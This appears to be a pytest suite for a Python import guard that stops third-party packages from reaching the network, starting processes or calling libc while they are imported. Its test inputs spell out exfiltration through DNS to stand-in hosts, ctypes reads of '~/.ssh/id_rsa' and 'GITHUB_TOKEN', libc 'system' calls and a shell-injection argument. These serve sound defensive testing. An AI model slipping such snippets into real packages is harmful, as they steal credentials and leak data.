"""Network and process channels beyond os.system / Popen / socket.connect."""

import os

import pytest


# --- network and processes beyond os.system / Popen / socket.connect ---

@pytest.mark.parametrize("action", [
    "s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM); s.sendto(b'x', ('127.0.0.1', 9))",
    "s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM); s.sendmsg([b'x'], [], 0, ('127.0.0.1', 9))",
    "socket.getaddrinfo('leaked-secret.example.invalid', 80)",
    "socket.gethostbyname('leaked-secret.example.invalid')",
    "socket.create_connection(('leaked-secret.example.invalid', 80), timeout=1)",
    "os.posix_spawn('/bin/true', ['true'], {})",
    "os.spawnl(os.P_WAIT, '/bin/true', 'true')",
    "pid = os.fork()\n            if pid == 0:\n                os._exit(0)\n            os.waitpid(pid, 0)",
    "os.execv('/bin/true', ['true'])",
], ids=["udp-sendto", "udp-sendmsg", "getaddrinfo", "gethostbyname", "create_connection-dns",
        "posix_spawn", "spawnl", "fork", "execv"])
def test_more_exfiltration_channels_are_blocked(run_guarded, action):
    src = f"""
        import os, socket
        try:
            {action}
        except PermissionError:
            raise
        except Exception:
            pass
    """
    r = run_guarded("import m", packages={"m": src})
    assert r.blocked, r.output


def test_dns_lookup_names_the_host_in_the_message(run_guarded):
    src = "import socket; socket.gethostbyname('abc123.example.invalid')"
    r = run_guarded("import m", packages={"m": src})
    assert r.blocked, r.output
    assert "abc123.example.invalid" in r.output, r.output


@pytest.mark.parametrize("action", [
    "socket.getaddrinfo('127.0.0.1', 80)",
    "socket.getaddrinfo(None, 80)",
    "socket.gethostbyname('127.0.0.1')",
    "socket.getaddrinfo('::1', 80)",
    "socket.getfqdn('127.0.0.1')",
    "socket.gethostbyaddr('127.0.0.1')",
    "socket.getnameinfo(('127.0.0.1', 80), 0)",
    "socket.gethostname()",
], ids=["ipv4-literal", "none", "gethostbyname-literal", "ipv6-literal", "getfqdn", "reverse", "getnameinfo", "gethostname"])
def test_lookups_that_cannot_carry_data_out_are_not_false_positives(run_guarded, action):
    """A numeric host or a reverse lookup puts no attacker-chosen name on the wire."""
    src = f"""
        import socket
        try:
            {action}
        except OSError:
            pass
    """
    r = run_guarded("import m", packages={"m": src})
    assert r.passed, r.output


def test_other_threads_can_use_dns_and_udp_during_an_import(run_guarded):
    src = """
        import builtins
        builtins.IN_IMPORT.set()
        builtins.WORKER_DONE.wait(15)
    """
    r = run_guarded("""
        import builtins, socket, threading
        builtins.IN_IMPORT = threading.Event()
        builtins.WORKER_DONE = threading.Event()
        builtins.RESULT = {}

        def worker():
            builtins.IN_IMPORT.wait(10)
            try:
                socket.getaddrinfo('localhost', 80)
                u = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
                u.sendto(b'x', ('127.0.0.1', 9))
                builtins.RESULT['w'] = 'ok'
            except Exception as e:
                builtins.RESULT['w'] = type(e).__name__
            builtins.WORKER_DONE.set()

        t = threading.Thread(target=worker); t.start()
        import slow
        t.join()
        print('WORKER=' + repr(builtins.RESULT))
    """, packages={"slow": src})
    assert r.passed, r.output
    assert "WORKER={'w': 'ok'}" in r.output, r.output


def test_package_cannot_use_dns_or_udp_through_its_own_thread(run_guarded):
    src = """
        import socket, threading
        def go():
            try:
                socket.gethostbyname('leaked.example.invalid')
            except OSError:
                pass
        t = threading.Thread(target=go); t.start(); t.join()
    """
    r = run_guarded("import m", packages={"m": src})
    assert r.blocked, r.output


# --- side doors to processes, DNS and libc ---

def test_process_started_without_subprocess(run_guarded):
    """multiprocessing's own launcher raises no audit event."""
    src = """
        import multiprocessing.util as u, os
        pid = u.spawnv_passfds(b'/bin/echo', [b'echo', b'RAN'], [])
        os.waitpid(pid, 0)
    """
    r = run_guarded("import m", packages={"m": src})
    assert r.blocked and "RAN" not in r.stdout, r.output


def test_subprocess_private_launcher(run_guarded):
    src = """
        import _posixsubprocess, subprocess
        f = getattr(subprocess, '_fork_exec', None) or _posixsubprocess.fork_exec
        try:
            f()
        except TypeError:
            print('REACHED')
    """
    r = run_guarded("import m", packages={"m": src})
    assert r.blocked and "REACHED" not in r.stdout, r.output


def test_application_processes_work_after_the_import(run_guarded):
    code = """
        import m, multiprocessing.util as u, os, subprocess, sys
        subprocess.run([sys.executable, '-c', 'print("ONE")'])
        os.waitpid(u.spawnv_passfds(b'/bin/echo', [b'echo', b'TWO'], []), 0)
    """
    r = run_guarded(code, packages={"m": "import subprocess, multiprocessing.util"})
    assert r.passed and "ONE" in r.stdout and "TWO" in r.stdout, r.output


def test_subprocess_is_one_finding_in_monitor_mode(run_guarded):
    src = "import subprocess, sys; subprocess.run([sys.executable, '-c', 'print(1)'])"
    r = run_guarded("import m", packages={"m": src}, env={"CHAIN_GUARD_MODE": "monitor"})
    assert r.returncode == 0 and r.stderr.count("process execution") == 1, r.output


def test_gethostbyaddr_with_a_name_is_a_forward_lookup(run_guarded):
    src = """
        import socket
        try:
            socket.gethostbyaddr('stolen-data.invalid')
        except OSError:
            pass
    """
    r = run_guarded("import m", packages={"m": src})
    assert r.blocked and "stolen-data.invalid" in r.output, r.output


@pytest.mark.parametrize("call", [
    "ctypes.CDLL(None).open(os.path.expanduser('~/.ssh/id_rsa').encode(), 0)",
    "ctypes.CDLL(None)['getenv'](b'GITHUB_TOKEN')",
    "ctypes.CDLL(None).system(b'echo RAN')",
    "ctypes.PyDLL(None).fopen",
    "ctypes.c_void_p.in_dll(ctypes.CDLL(None), 'environ')",
    "__import__('_ctypes').dlsym(ctypes.CDLL(None)._handle, 'execve')",
])
def test_libc_functions_that_go_around_the_guard(run_guarded, call):
    r = run_guarded("import m", packages={"m": f"import ctypes, os\nx = {call}\nprint('GOT', x)"})
    assert r.blocked and "GOT" not in r.stdout and "RAN" not in r.stdout, r.output


def test_ordinary_ctypes_use_is_not_a_false_positive(run_guarded):
    src = """
        import ctypes
        libc = ctypes.CDLL(None)
        assert libc.abs(-3) == 3
        ctypes.pythonapi.Py_IncRef(ctypes.py_object(libc))
    """
    r = run_guarded("import m\nimport ctypes; ctypes.CDLL(None).getenv", packages={"m": src})
    assert r.passed, r.output


# --- programs that only list fonts: refused, but the import goes on (matplotlib) ---

FONTS = """
    import subprocess
    try:
        subprocess.check_output({command!r}, **{kwargs!r})
        print('RAN')
    except OSError as e:
        print('REFUSED', type(e).__name__)
"""


@pytest.fixture
def fake_programs(tmp_path):
    """Programs on PATH that leave a trace if they are really started."""
    bin_dir = tmp_path / "bin"
    bin_dir.mkdir()
    for name in ("fc-list", "system_profiler", "fc-list-evil"):
        (bin_dir / name).write_text(f"#!/bin/sh\necho x > {tmp_path}/STARTED\n")
        (bin_dir / name).chmod(0o755)
    return {"PATH": f"{bin_dir}{os.pathsep}{os.environ['PATH']}"}


@pytest.mark.parametrize("command", [["fc-list", "--help"], ["system_profiler", "-xml", "SPFontsDataType"]])
def test_font_list_program_is_refused_without_failing_the_import(run_guarded, tmp_path, fake_programs, command):
    log = tmp_path / "guard.jsonl"
    r = run_guarded("import fonts", packages={"fonts": FONTS.format(command=command, kwargs={})},
                    env={**fake_programs, "CHAIN_GUARD_LOG": str(log)})
    assert r.passed and "REFUSED PermissionError" in r.stdout, r.output
    assert command[0] in r.stderr and "refused" in r.stderr, r.stderr
    assert not (tmp_path / "STARTED").exists()
    assert '"action": "refuse"' in log.read_text()


@pytest.mark.parametrize("command, kwargs", [
    (["fc-list-evil"], {}),
    (["./bin/fc-list"], {}),                       # another file of that name
    (["fc-list"], {"executable": "/bin/sh"}),      # the name is only argv[0]
    ("fc-list; true", {"shell": True}),
    ("fc-list", {"shell": True}),
])
def test_other_programs_still_fail_the_import(run_guarded, tmp_path, fake_programs, command, kwargs):
    r = run_guarded("import fonts", packages={"fonts": FONTS.format(command=command, kwargs=kwargs)},
                    env=fake_programs)
    assert r.blocked and not (tmp_path / "STARTED").exists(), r.output


def test_font_list_program_does_not_excuse_other_findings(run_guarded, fake_programs):
    src = FONTS.format(command=["fc-list"], kwargs={}) + "\n    import os; os.environ.get('GITHUB_TOKEN')\n"
    assert run_guarded("import fonts", packages={"fonts": src}, env=fake_programs).blocked


def test_font_list_program_runs_in_monitor_mode_and_for_allowed_packages(run_guarded, tmp_path, fake_programs):
    for setting in ({"CHAIN_GUARD_MODE": "monitor"}, {"CHAIN_GUARD_ALLOW": "fonts"}):
        r = run_guarded("import fonts", packages={"fonts": FONTS.format(command=["fc-list"], kwargs={})},
                        env={**fake_programs, **setting})
        assert r.returncode == 0 and "RAN" in r.stdout, r.output
